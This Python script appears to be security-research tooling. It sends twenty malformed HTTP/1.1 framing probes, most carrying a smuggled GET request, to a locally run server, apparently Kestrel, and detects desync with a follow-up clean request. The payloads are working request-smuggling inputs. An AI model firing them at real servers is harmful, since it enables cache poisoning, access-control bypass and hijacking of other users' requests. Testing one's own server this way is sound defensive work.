"""R56 H1 advanced framing probes — series D (NEW variants, not in R55 B-series).
Targets: duplicate identical CL, CL with VT/FF, obs-text header value, colon in
header name, HTTP/1.0 no-Host, negative CL, chunk-size leading zero / trailing
space, header line without colon, empty Host, TE chunked+identity, trailer
garbage, raw body parsed as chunk-size, LF-only chunked smuggle, space before
colon in CL header, quoted chunk extension, Connection keep-alive+close,
tab in request line, OPTIONS *.
Desync detector: clean GET on the SAME connection after each probe.
Run: python3 h1adv2.py  — or via TLS: python3 h1adv2.py tls
"""
import sys, socket, time, ssl, os

LOGDIR = os.environ.get('MSRC_LOGDIR', 'logs')
HOST = sys.argv[1] if len(sys.argv) > 1 else '127.0.0.1'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 18082
results = []
def log(m):
    print(m, flush=True); results.append(m)

class RespParser:
    def __init__(self):
        self.buf = b''
        self.resps = []
    def feed(self, data):
        self.buf += data
        while True:
            r = self._try_parse()
            if r is None:
                return
            self.resps.append(r)
            if r[0] == 'GARBAGE':
                self.buf = b''
                return
    def _try_parse(self):
        i = self.buf.find(b'\r\n')
        if i < 0:
            return None
        status = self.buf[:i].decode('latin1', 'replace')
        if not status.startswith('HTTP/'):
            return ('GARBAGE', status, b'')
        rest = self.buf[i+2:]
        j = rest.find(b'\r\n\r\n')
        if j < 0:
            return None
        head = rest[:j].decode('latin1', 'replace')
        body_start = i + 2 + j + 4
        headers = {}
        for line in head.split('\r\n'):
            if ':' in line:
                k, v = line.split(':', 1)
                headers[k.strip().lower()] = v.strip()
        chunked = headers.get('transfer-encoding', '').lower() == 'chunked'
        if chunked:
            pos = body_start
            body = b''
            while True:
                k = self.buf.find(b'\r\n', pos)
                if k < 0:
                    return None
                try:
                    size = int(self.buf[pos:k].split(b';')[0].strip(), 16)
                except ValueError:
                    return ('GARBAGE', f'bad chunk size {self.buf[pos:k]!r}', b'')
                pos = k + 2
                if size == 0:
                    t = self.buf.find(b'\r\n\r\n', pos)
                    if t < 0:
                        if self.buf[pos:pos+2] == b'\r\n':
                            t = pos
                        else:
                            return None
                    self.buf = self.buf[t+4:] if self.buf[t:t+4] == b'\r\n\r\n' else self.buf[pos+2:]
                    return (status, headers, body)
                if len(self.buf) < pos + size + 2:
                    return None
                body += self.buf[pos:pos+size]
                pos += size + 2
        cl = headers.get('content-length')
        if cl is not None:
            try:
                n = int(cl)
            except ValueError:
                return ('GARBAGE', f'bad CL {cl!r}', b'')
            if len(self.buf) < body_start + n:
                return None
            body = self.buf[body_start:body_start+n]
            self.buf = self.buf[body_start+n:]
            return (status, headers, body)
        self.buf = self.buf[body_start:]
        return (status, headers, b'')

def connect():
    # Windows port: plain TCP only (no TLS-proxy mode in this run).
    s = socket.create_connection((HOST, PORT), timeout=6)
    return s

def drain(s, wait=1.5):
    p = RespParser()
    s.settimeout(wait)
    try:
        while True:
            try:
                chunk = s.recv(65535)
            except socket.timeout:
                break
            if not chunk:
                p.resps.append(('CONN-CLOSED-BY-PEER', {}, b''))
                break
            p.feed(chunk)
    except Exception as e:
        p.resps.append((f'READ-ERR {type(e).__name__}: {e}', {}, b''))
    return p.resps

def fmt(resps):
    out = []
    for st, hd, body in resps:
        if isinstance(hd, dict):
            cl = hd.get('content-length', hd.get('transfer-encoding', '?'))
            out.append(f"{st} body={body!r} len-hdr={cl}")
        else:
            out.append(f"{st} {hd}")
    return out

def run(label, payload_fn, clean=True):
    log(f"\n=== {label} ===")
    s = connect()
    try:
        payload_fn(s)
    except Exception as e:
        log(f"  SEND-ERR {type(e).__name__}: {e}")
    resps = drain(s, 1.5)
    for r in fmt(resps):
        log(f"  {r}")
    if clean:
        try:
            s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n')
            resps2 = drain(s, 1.5)
            ok = any('kestrel-ok' in r for r in fmt(resps2))
            log(f"  clean-GET: {'OK-200' if ok else 'FAILED/CONTAMINATED'} :: {fmt(resps2)}")
        except Exception as e:
            log(f"  clean-GET SEND-ERR {type(e).__name__}: {e}")
    try: s.close()
    except Exception: pass

SMUGGLED = b'GET /smuggled HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n'

run("D1 duplicate CL identical '5' + '5' + body 5 + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 5\r\nContent-Length: 5\r\n\r\n12345' + SMUGGLED))
run("D2 CL '5\\x0b' (vertical tab) + body 5 + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 5\x0b\r\n\r\n12345' + SMUGGLED))
run("D3 CL '5\\x0c' (form feed) + body 5 + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 5\x0c\r\n\r\n12345' + SMUGGLED))
run("D4 header value obs-text 0x80",
    lambda s: s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Test: a\x80b\r\nConnection: close\r\n\r\n'))
run("D5 header name with colon 'X:Bad: 1'",
    lambda s: s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nX:Bad: 1\r\nConnection: close\r\n\r\n'))
run("D6 GET / HTTP/1.0 without Host",
    lambda s: s.sendall(b'GET / HTTP/1.0\r\nConnection: close\r\n\r\n'))
run("D7 CL '-5' (negative) + body + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: -5\r\n\r\n12345' + SMUGGLED))
run("D8 chunk-size '05' (leading zero) + body 5 + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n05\r\n12345\r\n0\r\n\r\n' + SMUGGLED))
run("D9 chunk-size '5 ' (trailing space) + body 5 + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n5 \r\n12345\r\n0\r\n\r\n' + SMUGGLED))
run("D10 header line without colon 'BadHeader'",
    lambda s: s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nBadHeader\r\nConnection: close\r\n\r\n'))
run("D11 empty Host value 'Host:'",
    lambda s: s.sendall(b'GET / HTTP/1.1\r\nHost:\r\nConnection: close\r\n\r\n'))
run("D12 TE 'chunked' + TE 'identity' (two TE headers) + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n0\r\n\r\n' + SMUGGLED))
run("D13 0-chunk + trailer 'GarbageTrailer: x' + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n5\r\n12345\r\n0\r\nGarbageTrailer: x\r\n\r\n' + SMUGGLED))
run("D14 TE chunked, raw body '12345\\r\\n' (parsed as chunk-size 0x12345=74565, server must wait)",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n12345\r\n'), clean=False)
def d15(s):
    s.sendall(b'POST /echo HTTP/1.1\nHost: 127.0.0.1\nTransfer-Encoding: chunked\n\n5\n12345\n0\n\n' + b'GET /smuggled HTTP/1.1\nHost: 127.0.0.1\nConnection: close\n\n')
run("D15 LF-only chunked + LF-only smuggled GET", d15)
run("D16 'Content-Length : 5' (space before colon)",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length : 5\r\n\r\n12345' + SMUGGLED))
run("D17 chunk '5; ext=\"a b\"' (quoted extension with space) + smuggled GET",
    lambda s: s.sendall(b'POST /echo HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n5; ext="a b"\r\n12345\r\n0\r\n\r\n' + SMUGGLED))
run("D18 'Connection: keep-alive, close'",
    lambda s: s.sendall(b'GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: keep-alive, close\r\n\r\n'))
run("D19 request line 'GET\\t/ HTTP/1.1' (tab separator)",
    lambda s: s.sendall(b'GET\t/ HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n'))
run("D20 'OPTIONS * HTTP/1.1'",
    lambda s: s.sendall(b'OPTIONS * HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n'))

open(os.path.join(LOGDIR, 'h1adv2_results.txt'),'w').write('\n'.join(results))
log("\nDONE")
